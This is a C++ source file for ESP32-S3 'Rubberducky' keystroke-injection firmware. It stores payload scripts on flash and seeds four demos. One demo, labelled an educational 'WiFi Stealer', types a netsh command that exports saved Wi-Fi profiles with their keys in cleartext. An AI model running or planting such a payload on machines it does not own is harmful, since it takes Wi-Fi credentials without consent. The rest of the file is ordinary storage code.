#include "PayloadStore.h"
#include "Config.h"
#include <SPIFFS.h>
#include <cstring>
#include <cstdio>

// ─── Demo Payloads ────────────────────────────────────────────────────────────

static const char* const DEMO_PAYLOADS[] = {
    "notepad",
    "browser",
    "WiFi",
    "sysinfo",
};

static const char* const DEMO_SCRIPTS[] = {
    // NOTEPAD
    "REM Abrir Bloc de notas y escribir mensaje\n"
    "REM Por ESP32-S3 Rubberducky\n"
    "DELAY 2000\n"
    "GUI r\n"
    "DELAY 500\n"
    "STRING notepad\n"
    "ENTER\n"
    "DELAY 1500\n"
    "STRING Hola desde ESP32-S3 Rubberducky!\n"
    "ENTER\n"
    "STRING Este mensaje fue escrito automaticamente.\n"
    "ENTER\n"
    "STRING --by ESP32-S3\n",

    // BROWSER - open browser and go to DuckTool
    "REM Abrir navegador y buscar\n"
    "DELAY 1500\n"
    "GUI r\n"
    "DELAY 500\n"
    "STRING https://ducktool.org\n"
    "ENTER\n"
    "DELAY 3000\n",

    // WiFi Stealer (educational demo)
    "REM Generar script para robar WiFi (demo)\n"
    "REM NO usar en equipos ajenos - solo educacion\n"
    "DELAY 2000\n"
    "GUI r\n"
    "DELAY 500\n"
    "STRING cmd\n"
    "ENTER\n"
    "DELAY 1000\n"
    "STRING netsh wlan show profile\n"
    "ENTER\n"
    "DELAY 1000\n"
    "STRING netsh wlan export profile folder=C:\\\\ key=clear\n"
    "ENTER\n",

    // SYSINFO - open CMD and run systeminfo
    "REM Obtener informacion del sistema\n"
    "DELAY 1500\n"
    "GUI r\n"
    "DELAY 500\n"
    "STRING cmd\n"
    "ENTER\n"
    "DELAY 1000\n"
    "STRING systeminfo | findstr /B /C:\"OS Name\" /C:\"OS Version\" /C:\"System Type\" /C:\"Total Physical Memory\"\n"
    "ENTER\n",
};

static const int DEMO_COUNT = sizeof(DEMO_SCRIPTS) / sizeof(DEMO_SCRIPTS[0]);

// ─── PayloadStore ─────────────────────────────────────────────────────────────

PayloadStore::PayloadStore() : m_init(false), m_count(0) {}

bool PayloadStore::begin() {
    if (m_init) return true;

#if USE_SD_CARD
    // SD card init would go here
    SPIFFS.begin(false);
#else
    if (!SPIFFS.begin(true)) {
        return false;
    }
#endif

    // Create payloads directory
    if (!SPIFFS.exists(PAYLOADS_DIR)) {
        SPIFFS.mkdir(PAYLOADS_DIR);
    }

    m_init = true;
    m_count = list(m_entries, 32);

    // If no payloads exist, create demo ones
    if (m_count == 0) {
        createDemoPayloads();
        m_count = list(m_entries, 32);
    }

    return true;
}

int PayloadStore::list(PayloadEntry entries[], int maxEntries) {
    if (!m_init) return 0;

    memset(entries, 0, sizeof(PayloadEntry) * maxEntries);

    File dir = SPIFFS.open(PAYLOADS_DIR);
    if (!dir) return 0;

    int count = 0;
    File f = dir.openNextFile();
    while (f && count < maxEntries) {
        if (!f.isDirectory()) {
            const char* name = f.name();
            // Get basename
            const char* base = strrchr(name, '/');
            if (base) base++;
            else base = name;

            // Check extension
            size_t len = strlen(base);
            if (len > 4) {
                const char* ext = base + len - 4;
                if (strcasecmp(ext, ".txt") == 0 || strcasecmp(ext, ".ducky") == 0) {
                    strncpy(entries[count].name, base, sizeof(entries[count].name) - 1);
                    entries[count].name[len - 4] = 0; // strip extension
                    snprintf(entries[count].filepath, sizeof(entries[count].filepath),
                             "%s/%s", PAYLOADS_DIR, base);
                    entries[count].size = f.size();
                    entries[count].enabled = true;
                    count++;
                }
            }
        }
        f = dir.openNextFile();
    }
    dir.close();

    // Sort alphabetically
    for (int i = 0; i < count - 1; i++) {
        for (int j = i + 1; j < count; j++) {
            if (strcasecmp(entries[j].name, entries[i].name) < 0) {
                PayloadEntry tmp = entries[i];
                entries[i] = entries[j];
                entries[j] = tmp;
            }
        }
    }

    return count;
}

char* PayloadStore::loadPayload(const char* filepath, size_t* outSize) {
    File f = SPIFFS.open(filepath, "r");
    if (!f) return nullptr;

    size_t size = f.size();
    char* buf = (char*)malloc(size + 1);
    if (!buf) {
        f.close();
        return nullptr;
    }

    f.read((uint8_t*)buf, size);
    buf[size] = 0;
    f.close();

    if (outSize) *outSize = size;
    return buf;
}

bool PayloadStore::savePayload(const char* name, const char* script, size_t len) {
    char path[160];
    snprintf(path, sizeof(path), "%s/%s.txt", PAYLOADS_DIR, name);

    File f = SPIFFS.open(path, "w");
    if (!f) return false;

    size_t written = f.write((const uint8_t*)script, len);
    f.close();

    return written == len;
}

bool PayloadStore::deletePayload(const char* filepath) {
    return SPIFFS.remove(filepath);
}

bool PayloadStore::renamePayload(const char* oldPath, const char* newName) {
    // Extract old filename
    const char* base = strrchr(oldPath, '/');
    if (base) base++;
    else base = oldPath;

    char newPath[160];
    snprintf(newPath, sizeof(newPath), "%s/%s.txt", PAYLOADS_DIR, newName);

    if (SPIFFS.exists(newPath)) return false;  // dest exists

    return SPIFFS.rename(oldPath, newPath);
}

void PayloadStore::createDemoPayloads() {
    for (int i = 0; i < DEMO_COUNT; i++) {
        size_t len = strlen(DEMO_SCRIPTS[i]);
        savePayload(DEMO_PAYLOADS[i], DEMO_SCRIPTS[i], len);
    }
}
